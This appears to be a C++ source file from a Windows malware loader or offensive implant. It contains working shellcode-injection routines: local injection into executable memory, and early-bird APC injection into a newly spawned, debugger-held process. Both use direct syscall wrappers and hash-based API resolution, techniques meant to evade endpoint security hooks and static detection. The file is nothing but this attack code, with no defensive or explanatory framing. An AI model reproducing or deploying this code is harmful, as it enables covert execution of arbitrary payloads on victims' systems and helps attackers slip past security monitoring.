#include "sys/Syscalls.h"
#include <windows.h>
#include "crt/Mystring.h"
#include "crt/MyWstring.h"
#include "execute.h"
#include "api_resolver/resolver.h"

bool LocalShellcodeInject(const Vector<BYTE>& shellcode) {
    if (shellcode.empty()) return false;

    if (!EnsureSyscallTable()) return false;

    HANDLE hProcess = (HANDLE)-1;
    PVOID baseAddr = nullptr;
    SIZE_T regionSize = shellcode.size();

    NTSTATUS st = s_NtAllocateVirtualMemory(
        hProcess,
        &baseAddr,
        0,
        &regionSize,
        MEM_RESERVE | MEM_COMMIT,
        PAGE_EXECUTE_READWRITE
    );
    if (st != 0 || !baseAddr) return false;

    SIZE_T written = 0;
    st = s_NtWriteVirtualMemory(
        hProcess,
        baseAddr,
        (PVOID)shellcode.data(),
        shellcode.size(),
        &written
    );
    if (st != 0 || written != shellcode.size()) {
        PVOID tmp = baseAddr;
        SIZE_T sz = 0;
        s_NtFreeVirtualMemory(hProcess, &tmp, &sz, MEM_RELEASE);
        return false;
    }

    HANDLE hThread = nullptr;
    st = s_NtCreateThreadEx(
        &hThread,
        THREAD_ALL_ACCESS,
        nullptr,
        hProcess,
        baseAddr,
        nullptr,
        0, 0, 0, 0,
        nullptr
    );
    if (st != 0 || !hThread) {
        PVOID tmp = baseAddr;
        SIZE_T sz = 0;
        s_NtFreeVirtualMemory(hProcess, &tmp, &sz, MEM_RELEASE);
        return false;
    }

    s_NtClose(hThread);

    return true;
}


bool RemoteShellcodeInject(const Vector<BYTE>& shellcode, const MyWString& targetPath) {
    if (shellcode.empty()) return false;

    if (!EnsureSyscallTable()) return false;
     
    PVOID k32 = GetModuleBaseByHash(H_KERNEL32_DLL, false);
    if (!k32) return false;
    
    pCreateProcessW      MyCreateProcessW      = (pCreateProcessW)     GetExportByHash(k32, H_CREATEPROCESSW);
    pTerminateProcess    MyTerminateProcess    = (pTerminateProcess)   GetExportByHash(k32, H_TERMINATEPROCESS);
    pCloseHandle         MyCloseHandle         = (pCloseHandle)        GetExportByHash(k32, H_CLOSEHANDLE);
    pWaitForSingleObject MyWaitForSingleObject = (pWaitForSingleObject)GetExportByHash(k32, H_WAITFORSINGLEOBJECT);

 

    pWaitForDebugEvent      MyWaitForDebugEvent      = (pWaitForDebugEvent)     GetExportByHash(k32, H_WAITFORDEBUGEVENT);
    pContinueDebugEvent     MyContinueDebugEvent     = (pContinueDebugEvent)    GetExportByHash(k32, H_CONTINUEDEBUGEVENT);
    pDebugActiveProcessStop MyDebugActiveProcessStop = (pDebugActiveProcessStop)GetExportByHash(k32, H_DEBUGACTIVEPROCESSSTOP);

    if (!MyCreateProcessW || !MyTerminateProcess || !MyCloseHandle ||
        !MyWaitForSingleObject || !MyWaitForDebugEvent || 
        !MyContinueDebugEvent || !MyDebugActiveProcessStop)
        return false;
    
    STARTUPINFOW si = { 0 };
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi = { 0 };

    BOOL ok = MyCreateProcessW(
        targetPath.c_str(),
        NULL, NULL, NULL,
        FALSE,
        DEBUG_ONLY_THIS_PROCESS, 
        NULL, NULL,
        &si,
        &pi);
    if (!ok) return false;

    DEBUG_EVENT dbgEvent;
    bool breakpointHit = false;
    
    while (MyWaitForDebugEvent(&dbgEvent, INFINITE)) {
        if (dbgEvent.dwDebugEventCode == EXCEPTION_DEBUG_EVENT) {
            if (dbgEvent.u.Exception.ExceptionRecord.ExceptionCode == EXCEPTION_BREAKPOINT) {
                breakpointHit = true;
                break;
            }
        }
        MyContinueDebugEvent(dbgEvent.dwProcessId, dbgEvent.dwThreadId, DBG_CONTINUE);
    }

    if (!breakpointHit) {
        MyTerminateProcess(pi.hProcess, 1);
        MyCloseHandle(pi.hThread);
        MyCloseHandle(pi.hProcess);
        return false;
    }

    PVOID  pRemote    = nullptr;
    SIZE_T regionSize = (SIZE_T)shellcode.size();

    NTSTATUS status = s_NtAllocateVirtualMemory(
        pi.hProcess, &pRemote, 0, &regionSize,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);

    if (!NT_SUCCESS(status) || !pRemote) {
        MyTerminateProcess(pi.hProcess, 1);
        MyCloseHandle(pi.hThread);
        MyCloseHandle(pi.hProcess);
        return false;
    }

    SIZE_T bytesWritten = 0;
    status = s_NtWriteVirtualMemory(
    pi.hProcess, pRemote,
    (PVOID)const_cast<BYTE*>(&shellcode[0]),    
    shellcode.size(), &bytesWritten);

    if (!NT_SUCCESS(status)) {
        MyTerminateProcess(pi.hProcess, 1);
        MyCloseHandle(pi.hThread);
        MyCloseHandle(pi.hProcess);
        return false;
    }

    PVOID  pBase      = pRemote;
    SIZE_T size       = shellcode.size();
    ULONG  oldProtect = 0;
    status = s_NtProtectVirtualMemory(
        pi.hProcess, &pBase, &size,
        PAGE_EXECUTE_READ, &oldProtect);

    if (!NT_SUCCESS(status)) {
        MyTerminateProcess(pi.hProcess, 1);
        MyCloseHandle(pi.hThread);
        MyCloseHandle(pi.hProcess);
        return false;
    }

    status = s_NtQueueApcThread(
        pi.hThread, pRemote, nullptr, nullptr, nullptr);

    if (!NT_SUCCESS(status)) {
        MyTerminateProcess(pi.hProcess, 1);
        MyCloseHandle(pi.hThread);
        MyCloseHandle(pi.hProcess);
        return false;
    }

    MyDebugActiveProcessStop(pi.dwProcessId);
    MyWaitForSingleObject(pi.hProcess, INFINITE);

    MyCloseHandle(pi.hThread);
    MyCloseHandle(pi.hProcess);
  
    return true;
}


DWORD WINAPI PayloadThread(LPVOID Param) {
    ThreadConfig* cfg = static_cast<ThreadConfig*>(Param);
    if (cfg) {
        RemoteShellcodeInject(*cfg->shellcode, *cfg->targetPath);
        delete cfg;
    }
    return 0;
}
     



